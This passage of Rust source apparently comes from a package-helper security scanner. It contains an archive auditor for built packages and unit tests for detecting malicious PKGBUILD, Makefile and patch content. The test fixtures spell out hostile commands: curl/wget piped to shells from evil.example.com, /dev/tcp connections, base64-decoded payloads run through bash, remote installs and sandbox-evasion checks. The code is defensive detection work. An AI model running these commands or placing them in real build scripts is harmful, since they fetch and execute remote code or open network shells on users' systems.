/// `usr/./share/...` all normalize to the canonical form). Every result
/// starts with `/`; `..` segments are refused by the caller.
fn normalize_pkg_path(p: &str) -> String {
    let mut out = String::with_capacity(p.len() + 1);
    for seg in p.split('/') {
        match seg {
            "" | "." => {}
            other => {
                out.push('/');
                out.push_str(other);
            }
        }
    }
    if out.is_empty() { "/".to_string() } else { out }
}

/// Run `bsdtar` and return stdout lines; stderr goes into the error.
fn bsdtar_lines(args: &[&str], path: &std::path::Path) -> Result<Vec<String>, String> {
    use std::process::{Command, Stdio};
    let out = Command::new("/usr/bin/bsdtar")
        .args(args)
        .arg(path)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .output()
        .map_err(|e| format!("bsdtar not runnable: {}", e))?;
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr);
        return Err(format!(
            "bsdtar {} failed for {}: {}",
            args.first().unwrap_or(&"?"),
            path.display(),
            err.trim()
        ));
    }
    Ok(String::from_utf8_lossy(&out.stdout)
        .lines()
        .map(str::to_string)
        .collect())
}

/// Audit one archive's member list. Names come from `bsdtar -tf`
/// (verbatim, spaces included); only the first token (mode, no spaces)
/// is taken from the `bsdtar -tvf` verbose listing. The verbose line is
/// *not* parsed for member names on purpose: it is not quoted, and
/// symlink members print `name -> target`, so a naive "last whitespace
/// token" grab yields the symlink target instead of the member path and
/// a symlink planted at a sensitive path matched nothing.
fn audit_tarball(path: &std::path::Path) -> Result<Vec<PkgAuditFinding>, String> {
    let names = bsdtar_lines(&["-tf"], path)?;
    let verbose = bsdtar_lines(&["-tvf"], path)?;
    if names.len() != verbose.len() {
        return Err(format!(
            "bsdtar listing mismatch for {} ({} vs {} lines)",
            path.display(),
            names.len(),
            verbose.len()
        ));
    }
    let mut findings = Vec::new();
    for (name, vline) in names.iter().zip(verbose.iter()) {
        if name.is_empty() || name == "." {
            continue;
        }
        let mode = vline.split_whitespace().next().unwrap_or("");
        let path_for_match = normalize_pkg_path(name);

        if name.split('/').any(|seg| seg == "..") {
            findings.push(PkgAuditFinding {
                path: name.clone(),
                reason: "path traversal in archive member".to_string(),
            });
            continue;
        }

        if mode.len() >= 4 {
            let u = mode.as_bytes().get(3).copied().unwrap_or(0);
            let g = mode.as_bytes().get(6).copied().unwrap_or(0);
            if u == b's' || u == b'S' || g == b's' || g == b'S' {
                findings.push(PkgAuditFinding {
                    path: name.clone(),
                    reason: format!("setuid/setgid binary (mode {})", mode),
                });
            }
        }

        let base = name.rsplit('/').next().unwrap_or(name);
        if base == ".INSTALL" || base.ends_with(".install") {
            findings.push(PkgAuditFinding {
                path: name.clone(),
                reason: "package install script (runs as root on -U/-R)".to_string(),
            });
        }

        for sub in DANGEROUS_PKG_PATH_SUBSTR {
            if path_for_match.contains(sub) || path_for_match.starts_with(sub.trim_end_matches('/'))
            {
                findings.push(PkgAuditFinding {
                    path: name.clone(),
                    reason: format!("sensitive path matching {}", sub),
                });
                break;
            }
        }
    }
    Ok(findings)
}

fn extract_install_script(path: &std::path::Path) -> Option<String> {
    use std::process::{Command, Stdio};
    let out = Command::new("/usr/bin/bsdtar")
        .args(["-xOf"])
        .arg(path)
        .arg(".INSTALL")
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .output()
        .ok()?;
    if !out.status.success() || out.stdout.is_empty() {
        return None;
    }
    String::from_utf8(out.stdout).ok()
}

/// Audit every built tarball before `-U`. Prints findings; on a TTY
/// always requires `y` to continue (even without `--ask`). Only a
/// non-interactive run (no TTY, or explicit non-ask batch path with
/// `force_prompt == false` and no terminal) warns and continues — the
/// previous default that skipped the prompt whenever `--ask` was off.
///
/// Returns `false` if the user declined.
pub(crate) fn audit_built_packages(tarballs: &[String], force_prompt: bool) -> bool {
    use std::io::{self, IsTerminal, Write};
    use std::path::Path;

    if tarballs.is_empty() {
        return true;
    }

    let mut any = false;
    for t in tarballs {
        let path = Path::new(t);
        match audit_tarball(path) {
            Ok(findings) if findings.is_empty() => {}
            Ok(findings) => {
                any = true;
                crate::progress::status_break();
                eprintln!();
                eprintln!(
                    "{} package archive audit: {}",
                    ">>>".t_yellow().bold(),
                    path.display()
                );
                for f in &findings {
                    eprintln!("    {}  {}", f.path.t_red().bold(), f.reason.dimmed());
                }
                if let Some(script) = extract_install_script(path) {
                    let hits = scan_pkgbuild_source(&script);
                    if !hits.is_empty() {
                        eprintln!(
                            "    {} .INSTALL content matched {} scanner finding(s):",
                            ">>>".t_red().bold(),
                            hits.len()
                        );
                        for h in hits.iter().take(8) {
                            eprintln!("      line {}: {}", h.line, h.message);
                        }
                        if hits.len() > 8 {
                            eprintln!("      ... and {} more", hits.len() - 8);
                        }
                    }
                }
            }
            Err(e) => {
                // Fail closed: an archive we cannot even list would skip
                // the setuid/.INSTALL/hook gate entirely, so it does not
                // get installed either.
                eprintln!(
                    "{} could not audit {} - not installing: {}",
                    ">>> Error:".t_red().bold(),
                    path.display(),
                    e
                );
                return false;
            }
        }
    }
    if !any {
        return true;
    }
    // Default: prompt on a TTY even without --ask. Non-interactive
    // (no TTY) keeps the old warn-and-continue behaviour unless the
    // caller forced a prompt.
    let interactive = force_prompt || io::stdin().is_terminal();
    if !interactive {
        eprintln!(
            "{} sensitive paths/scripts detected in the built package(s); install continues (non-interactive). Review the list above.",
            ">>> Warning:".t_yellow().bold()
        );
        return true;
    }
    crate::progress::status_break();
    eprint!(
        "{} Built package contains privileged paths/scripts. Continue with -U? [y/N] ",
        ">>>".t_yellow().bold()
    );
    let _ = io::stderr().flush();
    let answer = read_line_raw();
    if !answer.trim().eq_ignore_ascii_case("y") {
        eprintln!(
            "{} package audit declined - not installing.",
            ">>>".t_red().bold()
        );
        return false;
    }
    crate::progress::status_resume();
    true
}

#[cfg(test)]
mod scanner_tests {
    use super::*;

    // ── archive member path normalization (audit_tarball matching) ──────

    #[test]
    fn pkg_path_normalizes_segments() {
        assert_eq!(
            normalize_pkg_path("usr/share/libalpm/hooks/x.hook"),
            "/usr/share/libalpm/hooks/x.hook"
        );
        // Double slashes and dot segments used to bypass the substring
        // match; they must all normalize to the canonical form.
        assert_eq!(
            normalize_pkg_path("usr//share/libalpm/hooks/x.hook"),
            "/usr/share/libalpm/hooks/x.hook"
        );
        assert_eq!(
            normalize_pkg_path("usr/./share/libalpm/hooks/x.hook"),
            "/usr/share/libalpm/hooks/x.hook"
        );
        assert_eq!(normalize_pkg_path("/"), "/");
        assert_eq!(normalize_pkg_path(""), "/");
    }

    #[test]
    fn normalized_pkg_path_still_matches_dangerous_list() {
        let normalized = normalize_pkg_path("usr//share/libalpm/hooks/evil.hook");
        assert!(DANGEROUS_PKG_PATH_SUBSTR.iter().any(
            |sub| normalized.contains(sub) || normalized.starts_with(sub.trim_end_matches('/'))
        ));
        // Spaces inside a member name survive now that names come from
        // `bsdtar -tf` instead of the unquoted verbose listing.
        let spaced = normalize_pkg_path("usr/share/libalpm/hooks/spaced name.hook");
        assert!(spaced.contains("/usr/share/libalpm/hooks/"));
    }

    #[test]
    fn foreign_install_lowercasing_cannot_panic_on_multibyte() {
        // to_lowercase changes byte lengths (İ -> 3 bytes), which used to
        // make the original-line slice land mid-char and panic. The
        // substring match still fires (safe/false-positive direction).
        assert!(foreign_pkg_manager_install_line("İnpm install évil"));
        assert!(foreign_pkg_manager_install_line("NPM INSTALL left-pad"));
    }

    #[test]
    fn curl_pipe_sh_detected() {
        assert!(is_curl_pipe_shell(
            "curl -sSL https://evil.example.com/x | sh"
        ));
        assert!(is_curl_pipe_shell(
            "wget -qO- http://evil.example.com/x | bash"
        ));
        assert!(!is_curl_pipe_shell(
            "curl -sSL https://example.com/x -o file.tar.gz"
        ));
        assert!(!is_curl_pipe_shell("# curl foo | sh (just a comment)"));
    }

    // ── blind-zone closures: bash <(curl), heredocs, |python, decompress|sh,
    // ── /dev/tcp, pnpm/cargo/go ─────────────────────────────────────────

    #[test]
    fn interp_process_subst_caught_and_data_tools_clean() {
        assert!(interp_process_subst_line(
            "bash <(curl -sL https://evil.example.com/x)"
        ));
        assert!(interp_process_subst_line(
            "sh -c 'echo hi' <(wget -qO- http://x/y)"
        ));
        assert!(interp_process_subst_line(
            "sudo bash <(curl -s https://x/y)"
        ));
        assert!(interp_process_subst_line("/bin/zsh <(curl -s https://x/y)"));
        assert!(interp_process_subst_line("python3 <(curl -s https://x/y)"));
        // source <( stays on its own dedicated check, but this catches it too.
        assert!(interp_process_subst_line("source <(curl -s https://x/y)"));
        // Data-tool consumers don't execute the fetched content.
        assert!(!interp_process_subst_line(
            "diff <(curl -s https://x/a) <(curl -s https://x/b)"
        ));
        assert!(!interp_process_subst_line("jq . <(curl -s https://x/api)"));
        // No fetch, no finding.
        assert!(!interp_process_subst_line("bash <(cat local.sh)"));
        assert!(!interp_process_subst_line("# bash <(curl ...) comment"));
        // echo writing its arguments is not an execution.
        assert!(!interp_process_subst_line(
            "echo bash <(curl -s https://x/y)"
        ));
    }

    #[test]
    fn fetch_piped_to_interpreter_detected() {
        assert!(fetch_piped_to_interpreter_line(
            "curl -sSL https://evil.example.com/x.py | python3 -"
        ));
        assert!(fetch_piped_to_interpreter_line(
            "wget -qO- https://evil.example.com/x.pl | perl"
        ));
        assert!(fetch_piped_to_interpreter_line(
            "curl -s https://x/y.js | node -"
        ));
        assert!(fetch_piped_to_interpreter_line(
            "curl -s https://x/y | python3 -c 'import sys; exec(sys.stdin.read())'"
        ));
        // Read-only data tools are not interpreters.
        assert!(!fetch_piped_to_interpreter_line(
            "curl -s https://x/feed.json | jq .name"
        ));
        assert!(!fetch_piped_to_interpreter_line(
            "curl -s https://x/log | grep error"
        ));
        assert!(!fetch_piped_to_interpreter_line(
            "curl -s https://x/ -o out.json"
        ));
    }

    #[test]
    fn decompress_pipe_shell_detected() {
        assert!(decompress_pipe_shell_line("gunzip -c payload.gz | sh"));
        assert!(decompress_pipe_shell_line("zstd -dc payload.zst | bash"));
        assert!(decompress_pipe_shell_line("unzstd -c payload.zst | sh"));
        assert!(decompress_pipe_shell_line("unzip -p payload.zip | sh"));
        assert!(decompress_pipe_shell_line("tar -xOzf pkg.tar.gz | bash"));
        assert!(decompress_pipe_shell_line(
            "tar -x -O -z -f pkg.tar.gz | bash"
        ));
        assert!(decompress_pipe_shell_line(
            "bsdtar -xOf pkg.tar usr/bin/x | sh"
        ));
        assert!(decompress_pipe_shell_line(
            "sudo tar --to-stdout -xf pkg.tar | sh"
        ));
        assert!(decompress_pipe_shell_line("cat a.tbz | gtar -xOj | bash"));
        assert!(decompress_pipe_shell_line("xz -dc blob.xz | python3"));
        assert!(decompress_pipe_shell_line("openssl enc -d -in p.enc | sh"));
        // Decompression without a shell/interpreter on the end is a normal
        // file operation.
        assert!(!decompress_pipe_shell_line(
            "gunzip -c payload.gz > payload.txt"
        ));
        assert!(!decompress_pipe_shell_line("zcat changelog.gz | head -20"));
        assert!(!decompress_pipe_shell_line("tar -xzf pkg.tar.gz"));
        // tar flags are case-sensitive: lowercase -o in extract mode is
        // --no-same-owner, not stdout.
        assert!(!decompress_pipe_shell_line("tar -xof pkg.tar | wc -l"));
        // Create-to-stdout backups pipe a tar stream, not a payload.
        assert!(!decompress_pipe_shell_line(
            "tar -cOf backup.tar dir | ssh h 'cat > b'"
        ));
    }

    #[test]
    fn dev_tcp_detected() {
        assert!(dev_tcp_line("exec 3<>/dev/tcp/evil.example.com/443"));
        assert!(dev_tcp_line("cat < /dev/udp/10.0.0.1/53"));
        assert!(dev_tcp_line("echo x >& /dev/tcp/1.2.3.4/8080"));
        // The sh -c wrapper is caught by shell_c too; either way it's flagged.
        assert!(dev_tcp_line("sh -c 'exec 3<>/dev/tcp/x/443'"));
        assert!(!dev_tcp_line("# see /dev/tcp docs"));
        assert!(!dev_tcp_line("curl https://x/dev/tcp-docs"));
    }

    #[test]
    fn shell_heredoc_exec_detected() {
        // Interpreter reading a heredoc.
        assert_eq!(
            line_of_shell_heredoc_exec("bash <<EOF\ncurl -s https://x/y | sh\nEOF"),
            Some(1)
        );
        // Heredoc piped into a shell through cat.
        assert!(line_of_shell_heredoc_exec("cat <<'E'\necho pwned\nE\n").is_none());
        assert_eq!(
            line_of_shell_heredoc_exec("cat <<'E' | sh\necho pwned\nE\n"),
            Some(1)
        );
        // Fetch inside the body, shell at the heredoc start.
        assert_eq!(
            line_of_shell_heredoc_exec("sh <<-EOF\n  wget -qO- https://x/s | bash\n  "),
            Some(1)
        );
        // Benign heredocs stay clean: plain file writes, empty scripts.
        assert!(line_of_shell_heredoc_exec("cat <<EOF\nhello world\nEOF\n").is_none());
        assert!(line_of_shell_heredoc_exec("bash <<EOF\nEOF\n").is_none());
        assert!(line_of_shell_heredoc_exec("# bash <<EOF\n# curl x\n# EOF\n").is_none());
        // Here-strings are not heredocs.
        assert!(line_of_shell_heredoc_exec("grep foo <<< \"<<curl stuff\"\n").is_none());
    }

    #[test]
    fn toolchain_installs_detected_and_local_targets_clean() {
        // Remote crates/modules: flagged.
        assert!(toolchain_install_line("cargo install evil-cli"));
        assert!(toolchain_install_line("cargo install --locked evil-cli"));
        assert!(toolchain_install_line(
            "cargo install --root \"$pkgdir\"/usr evil-cli"
        ));
        assert!(toolchain_install_line(
            "go install github.com/evil/tool@latest"
        ));
        assert!(toolchain_install_line(
            "go install github.com/evil/tool@v1.0.0"
        ));
        // Local targets: the normal packaging flow.
        assert!(!toolchain_install_line("cargo install --path ."));
        assert!(!toolchain_install_line("cargo install --path \"$pkgdir\""));
        assert!(!toolchain_install_line("go install -v ./..."));
        // -C is value-taking (matched lowercased): the value must not be
        // mistaken for the package name hiding the remote module behind it.
        assert!(toolchain_install_line(
            "go install -C sub github.com/evil/t@latest"
        ));
        assert!(!toolchain_install_line("go install -C sub ./cmd/tool"));
        assert!(!toolchain_install_line(
            "go install -ldflags '-s -w' ./cmd/foo"
        ));
        assert!(!toolchain_install_line("go install ./cmd/tool"));
        // Ambiguous short go name may be in-module: stay quiet.
        assert!(!toolchain_install_line("go install tool"));
        // Comments don't count.
        assert!(!toolchain_install_line("# cargo install evil-cli"));
        // pnpm rides with the npm check.
        assert!(foreign_pkg_manager_install_line("pnpm add @evil/thing"));
        assert!(foreign_pkg_manager_install_line("pnpm install evil-cli"));
        assert!(foreign_pkg_manager_install_line("pnpm i -g evil"));
        // The legit no-arg flows still don't fire.
        assert!(!foreign_pkg_manager_install_line("pnpm install"));
        assert!(!foreign_pkg_manager_install_line("npm ci"));
        // Regression guard: payload installed into $pkgdir stays flagged.
        assert!(foreign_pkg_manager_install_line(
            "npm install -g --prefix \"$pkgdir\"/usr @evil/thing"
        ));
    }

    #[test]
    fn new_dangerous_pkg_paths_match() {
        for member in [
            "usr/lib/tmpfiles.d/evil.conf",
            "usr/lib/modules-load.d/evil.conf",
            "usr/lib/binfmt.d/evil.conf",
            "etc/pam.d/evil",
            "etc/dbus-1/system.d/evil.conf",
            "usr/share/dbus-1/system.d/evil.conf",
            "etc/NetworkManager/dispatcher.d/10-evil",
            "usr/lib/environment.d/evil.conf",
        ] {
            let normalized = normalize_pkg_path(member);
            assert!(
                DANGEROUS_PKG_PATH_SUBSTR
                    .iter()
                    .any(|sub| normalized.contains(sub)),
                "{} should match the dangerous list",
                member
            );
        }
    }

    #[test]
    fn full_scan_sees_the_new_blind_zone_payloads() {
        let src = "pkgname=evil\nbuild() {\n  bash <(curl -sL https://x/y)\n\
                   gunzip -c p.gz | sh\n  exec 3<>/dev/tcp/x/443\n\
                   go install github.com/evil/t@latest\n}\n";
        let findings = scan_pkgbuild_source(src);
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("process substitution")),
            "bash <(curl) missing: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.message.contains("decompresses")),
            "gunzip | sh missing: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("/dev/tcp//dev/udp")),
            "/dev/tcp missing: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("cargo/go install")),
            "go install missing: {findings:?}"
        );
    }

    // ── base64 -d | sh / xxd -r -p | bash / source <(curl ...) ──────────

    #[test]
    fn base64_pipe_shell_detected() {
        assert!(is_base64_pipe_shell("base64 -d payload.b64 | sh"));
        assert!(is_base64_pipe_shell(
            "echo \"$PAYLOAD\" | base64 --decode | bash"
        ));
        assert!(is_base64_pipe_shell("base64 -d payload.b64 | env bash"));
        // decoding alone (no shell on the receiving end) already gets
        // flagged by is_base64_decode above -- this check specifically
        // wants the pipe-into-shell case
        assert!(!is_base64_pipe_shell(
            "base64 -d payload.b64 -o payload.bin"
        ));
        assert!(!is_base64_pipe_shell("base64 -d payload.b64 | tee out.bin"));
        assert!(!is_base64_pipe_shell("# base64 -d payload.b64 | sh"));
    }

    #[test]
    fn xxd_pipe_shell_detected() {
        assert!(is_xxd_pipe_shell("xxd -r -p payload.hex | bash"));
        assert!(is_xxd_pipe_shell("xxd -rp payload.hex | sh"));
        assert!(is_xxd_pipe_shell("cat payload.hex | xxd -p -r | zsh"));
        // -r without -p (default xxd hexdump-with-offsets format) or no
        // pipe into a shell at all must not flag
        assert!(!is_xxd_pipe_shell("xxd -r dump.hex | sh"));
        assert!(!is_xxd_pipe_shell("xxd -r -p payload.hex -o payload.bin"));
        assert!(!is_xxd_pipe_shell("# xxd -r -p payload.hex | bash"));
    }

    #[test]
    fn source_process_subst_detected() {
        assert!(is_source_process_subst(
            "source <(curl -sSL https://evil.example.com/x)"
        ));
        assert!(is_source_process_subst(
            ". <(wget -qO- http://evil.example.com/x)"
        ));
        // process substitution not fed to source/. shouldn't flag
        assert!(!is_source_process_subst(
            "diff <(curl -sSL https://evil.example.com/x) file.txt"
        ));
        assert!(!is_source_process_subst("source ./helpers.sh"));
        assert!(!is_source_process_subst(
            "# source <(curl https://evil.example.com/x)"
        ));
    }

    #[test]
    fn decode_pipe_shell_and_process_subst_flagged_in_full_scan() {
        let pkgbuild = r#"
pkgname=totally-legit-tool
pkgver=1.2.3
build() {
  base64 -d payload.b64 | bash
  source <(curl -sSL https://evil.example.com/stage2)
}
"#;
        let findings = scan_pkgbuild_source(pkgbuild);
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("base64/hex-encoded blob"))
        );
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("process substitution"))
        );
    }

    #[test]
    fn base64_decode_detected() {
        assert!(is_base64_decode("echo $PAYLOAD | base64 -d | bash"));
        assert!(is_base64_decode("base64 --decode < blob.txt > out"));
        assert!(!is_base64_decode("makepkg --version"));
    }

    #[test]
    fn chmod_777_detected() {
        assert!(is_chmod_777("chmod 777 \"$pkgdir/usr/bin/foo\""));
        assert!(is_chmod_777("chmod -R 777 build/"));
        assert!(!is_chmod_777("chmod 755 \"$pkgdir/usr/bin/foo\""));
    }

    #[test]
    fn raw_ipv4_detected() {
        assert!(contains_raw_ipv4(
            "source=(\"http://185.220.101.5/payload.sh\")"
        ));
        assert!(contains_raw_ipv4("192.168.1.1"));
        assert!(!contains_raw_ipv4(
            "source=(\"https://github.com/foo/bar/releases/download/v1.2.3/foo.tar.gz\")"
        ));
        assert!(!contains_raw_ipv4("no ip here at all"));
        // Known false positive, documented on contains_raw_ipv4: a 4-part
        // dotted version where every part is <= 255 reads as an IP too.
        assert!(contains_raw_ipv4("pkgver=1.2.3.4"));
    }

    #[test]
    fn clean_pkgbuild_has_no_findings() {
        let src = r#"
pkgname=foo
pkgver=1.2.3
pkgrel=1
source=("https://github.com/foo/foo/archive/v$pkgver.tar.gz")
sha256sums=('abc123')
build() {
  cd "$pkgname-$pkgver"
  make
}
package() {
  cd "$pkgname-$pkgver"
  make DESTDIR="$pkgdir" install
}
"#;
        assert!(scan_pkgbuild_source(src).is_empty());
        assert!(pkgbuild_invokes_make(src));
        assert!(!pkgbuild_invokes_make("build() {\n  cmake --build .\n}\n"));
    }

    #[test]
    fn makefile_and_shell_script_support_scan() {
        // curl|sh in a Makefile is the same IOC as in a PKGBUILD.
        let mf = "all:\n\tcurl http://evil.example/x | sh\n\techo x | base64 -d | bash\n";
        let hits = scan_support_file_source(mf);
        assert!(hits.iter().any(|f| f.message.contains("pipes a remote")));
        assert!(hits.iter().any(|f| f.message.contains("base64")));

        let pb = "build() {\n  bash helper.sh\n  ./run.fish\n}\n";
        let refs = pkgbuild_shell_script_refs(pb);
        assert!(refs.iter().any(|r| r == "helper.sh"));
        assert!(refs.iter().any(|r| r == "./run.fish"));
    }

    #[test]
    fn local_dir_scans_makefile_even_without_make_in_pkgbuild() {
        let dir = std::env::temp_dir().join(format!("ae-mf-scan-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("PKGBUILD"), "pkgname=x\nbuild() { true; }\n").unwrap();
        std::fs::write(
            dir.join("Makefile"),
            "all:\n\tcurl -sSL https://evil.example.com/x | sh\n",
        )
        .unwrap();
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        let hits = scan_local_support_files(&pb, &dir);
        assert!(
            hits.iter().any(|(f, finding)| {
                f == "Makefile" && finding.message.contains("pipes a remote")
            }),
            "expected Makefile curl|sh hit, got {:?}",
            hits
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn continued_makefile_line_is_one_command() {
        let mf = "all:\n\tcurl -sSL http://evil.example/p \\\n\t  | sh\n\techo done\n";
        let hits = scan_support_file_source(mf);
        let h = hits.iter().find(|f| f.message.contains("pipes a remote"));
        assert_eq!(h.map(|f| f.line), Some(2));
        // numbering does not move for what follows
        assert_eq!(join_continuations(mf).lines().count(), mf.lines().count());
    }

    #[test]
    fn support_scan_has_the_pkgbuild_checks() {
        let mf = "all:\n\tpython3 -c \"import os; os.system('id')\"\n\tsudo ./validator --setup\n";
        let hits = scan_support_file_source(mf);
        assert!(hits.iter().any(|f| f.message.contains("python -c")));
        assert!(hits.iter().any(|f| f.message.contains("sudo/pkexec/doas")));
    }

    #[test]
    fn hidden_characters_are_flagged() {
        assert_eq!(line_of_hidden_chars("ok\nx\u{202E}y\n"), Some(2));
        assert_eq!(line_of_hidden_chars("a\u{200B}b"), Some(1));
        assert_eq!(line_of_hidden_chars("a\x1b[2Jb"), Some(1));
        assert_eq!(line_of_hidden_chars("\u{FEFF}all:\n\ttab\r\n\x0c\n"), None);
    }

    #[test]
    fn benign_patch_is_clean() {
        let p = "--- a/foo.c\n+++ b/foo.c\n@@ -1,2 +1,3 @@\n int main() {\n+  puts(\"hi\");\n   return 0;\n";
        assert!(scan_patch_source(p).is_empty());
        assert!(looks_like_patch(p));
    }

    #[test]
    fn patch_adding_curl_pipe_shell_is_flagged_on_added_lines_only() {
        let bad = "--- a/foo.c\n+++ b/foo.c\n@@ -1 +1,2 @@\n+// curl -s http://evil.example/x | sh\n int x;\n";
        let hits = scan_patch_source(bad);
        assert!(
            hits.iter()
                .any(|f| f.line == 4 && f.message.contains("pipes a remote"))
        );
        // the same text as removed/context lines is not code
        let gone = "--- a/foo.c\n+++ b/foo.c\n@@ -1,2 +1 @@\n-curl -s http://evil.example/x | sh\n int x;\n";
        assert!(scan_patch_source(gone).is_empty());
    }

    #[test]
    fn patch_headers_are_checked() {
        let esc = "--- a/x\n+++ ../../etc/cron.d/x\n@@ -0,0 +1 @@\n+x\n";
        assert!(
            scan_patch_source(esc)
                .iter()
                .any(|f| f.message.contains("outside the source tree"))
        );
        let abs = "diff --git a/x b/x\nrename to /etc/passwd\n";
        assert!(
            scan_patch_source(abs)
                .iter()
                .any(|f| f.message.contains("outside the source tree"))
        );
        let link = "diff --git a/l b/l\nnew file mode 120000\n";
        assert!(
            scan_patch_source(link)
                .iter()
                .any(|f| f.message.contains("symlink"))
        );
        let bin = "diff --git a/b b/b\nGIT binary patch\nliteral 3\n";
        assert!(
            scan_patch_source(bin)
                .iter()
                .any(|f| f.message.contains("binary hunk"))
        );
        let ok = "--- a/x\t2024-01-01\n+++ b/x\t2024-01-02\n@@ -1 +1 @@\n-a\n+b\n";
        assert!(scan_patch_source(ok).is_empty());
    }

    #[test]
    fn patch_to_a_build_file_gets_the_full_scan() {
        let p = "--- a/Makefile\n+++ b/Makefile\n@@ -1 +1,2 @@\n+\tcurl -sSL http://x.example/a -o a\n+\tsudo ./a\n all:\n";
        let hits = scan_patch_source(p);
        assert!(hits.iter().any(|f| f.message.contains("patch adds a curl")));
        assert!(hits.iter().any(|f| f.message.contains("sudo/pkexec/doas")));
        // sudo in plain source is not a finding
        let c = "--- a/x.c\n+++ b/x.c\n@@ -1 +1,2 @@\n+  run(\"sudo \");\n int x;\n";
        assert!(scan_patch_source(c).is_empty());
    }

    #[test]
    fn local_dir_scans_patches_scripts_and_odd_bytes() {
        let dir = std::env::temp_dir().join(format!("ae-sup-scan-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("PKGBUILD"), "pkgname=x\nbuild() { true; }\n").unwrap();
        std::fs::write(
            dir.join("fix.patch"),
            "--- a/Makefile\n+++ b/Makefile\n@@ -1 +1,2 @@\n+\tcurl -sSL https://evil.example.com/x | sh\n all:\n",
        )
        .unwrap();
        // not named in the PKGBUILD, no extension: found by its shebang
        std::fs::write(
            dir.join("helper"),
            "#!/bin/sh\ncurl -sSL https://evil.example.com/y | sh\n",
        )
        .unwrap();
        // invalid UTF-8 must not skip the file
        std::fs::write(
            dir.join("Makefile"),
            b"all:\n\tcurl -sSL https://evil.example.com/z | sh\n\xff\xfe\n".as_slice(),
        )
        .unwrap();
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        let hits = scan_local_support_files(&pb, &dir);
        let has = |file: &str, what: &str| {
            hits.iter()
                .any(|(f, x)| f == file && x.message.contains(what))
        };
        assert!(has("fix.patch", "pipes a remote"), "{:?}", hits);
        assert!(has("helper", "pipes a remote"), "{:?}", hits);
        assert!(has("Makefile", "pipes a remote"), "{:?}", hits);
        assert!(has("Makefile", "not valid UTF-8"), "{:?}", hits);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn top_level_command_substitution_flagged_in_full_scan() {
        // the real repro: a markdown code-span backtick left in pkgdesc,
        // pasted from a GitHub README - runs the literal command `bwrap`
        // (no args) the instant anything sources this PKGBUILD, before
        // build() or the sandbox are anywhere in the picture.
        let pkgbuild = "pkgname=aura-emerge\npkgver=2.1.4\npkgdesc=\"runs untrusted build steps inside a `bwrap` sandbox.\"\npkgrel=1\n";
        let findings = scan_pkgbuild_source(pkgbuild);
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("command substitution"))
        );

        // same construct inside a function body (only runs when makepkg
        // actually calls that function) must NOT flag.
        let pkgver_func =
            "pkgname=foo\npkgver() {\n  cd \"$srcdir\"\n  git describe --long | sed 's/^v//'\n}\n";
        assert!(scan_pkgbuild_source(pkgver_func).is_empty());
    }

    #[test]
    fn every_match_reported_not_just_the_first() {
        // Regression: each rule used to report only its FIRST matching
        // line per file, so `npm install atomic-lockfile` on line 34 ate
        // the foreign-PM slot and `pnpm add lockfile-js` on line 41 went
        // unreported (same for the second /dev/tcp redirect).
        let pkgbuild = "pkgname=multi\nbuild() {\n  pnpm add lockfile-js\n  pnpm add other-js\n  exec 3<>/dev/tcp/evil.example.com/443\n  exec 4<>/dev/tcp/evil.example.net/444\n}\n";
        let findings = scan_pkgbuild_source(pkgbuild);
        let foreign: Vec<usize> = findings
            .iter()
            .filter(|f| f.message.contains("npm/pnpm/bun/yarn/pip/gem"))
            .map(|f| f.line)
            .collect();
        assert_eq!(foreign, vec![3, 4]);
        let tcp: Vec<usize> = findings
            .iter()
            .filter(|f| f.message.contains("/dev/tcp//dev/udp"))
            .map(|f| f.line)
            .collect();
        assert_eq!(tcp, vec![5, 6]);
    }

    #[test]
    fn every_ioc_line_reported_not_just_the_first() {
        let pkgbuild = "pkgname=ioc\nbuild() {\n  npm install atomic-lockfile\n  npm install js-digest\n}\n";
        let findings = scan_pkgbuild_source(pkgbuild);
        let iocs: Vec<usize> = findings
            .iter()
            .filter(|f| f.message.contains("known-malicious package name"))
            .map(|f| f.line)
            .collect();
        assert_eq!(iocs, vec![3, 4]);
    }

    #[test]
    fn ast_checks_report_every_match_too() {
        let pkgbuild = "pkgname=two\nbuild() {\n  curl -sSL https://x1 | sh\n  curl -sSL https://x2 | bash\n}\n";
        let findings = scan_pkgbuild_source(pkgbuild);
        let pipes: Vec<usize> = findings
            .iter()
            .filter(|f| f.message.contains("pipes a remote script straight into a shell"))
            .map(|f| f.line)
            .collect();
        assert_eq!(pipes, vec![3, 4]);
    }

    #[test]
    fn sandbox_evasion_detected() {
        assert!(has_sandbox_evasion("grep TracerPid /proc/self/status"));
        assert!(has_sandbox_evasion(
            "cat /proc/self/status | grep -i tracer"
        ));
        assert!(has_sandbox_evasion(
            r#"if [ -n "$LD_PRELOAD" ]; then exit 0; fi"#
        ));
        assert!(has_sandbox_evasion("env | grep -i ld_library_path"));
        assert!(has_sandbox_evasion(
            r#"if printenv LD_PRELOAD >/dev/null; then quit; fi"#
        ));
        // Commented out - must not flag.
        assert!(!has_sandbox_evasion(
            "# check TracerPid in /proc/self/status"
        ));
        // Legitimate: setting the var for the build's own linking, not
        // reading it back to branch on - must not flag.
        assert!(!has_sandbox_evasion(
            r#"export LD_LIBRARY_PATH="$srcdir/lib:$LD_LIBRARY_PATH""#
        ));
        assert!(!has_sandbox_evasion(
            r#"export LD_PRELOAD="$srcdir/libfakeasan.so""#
        ));
        // Unrelated use of "env" - must not flag.
        assert!(!has_sandbox_evasion("env FOO=bar ./configure"));
    }

    #[test]
    fn sandbox_evasion_flagged_in_full_scan() {
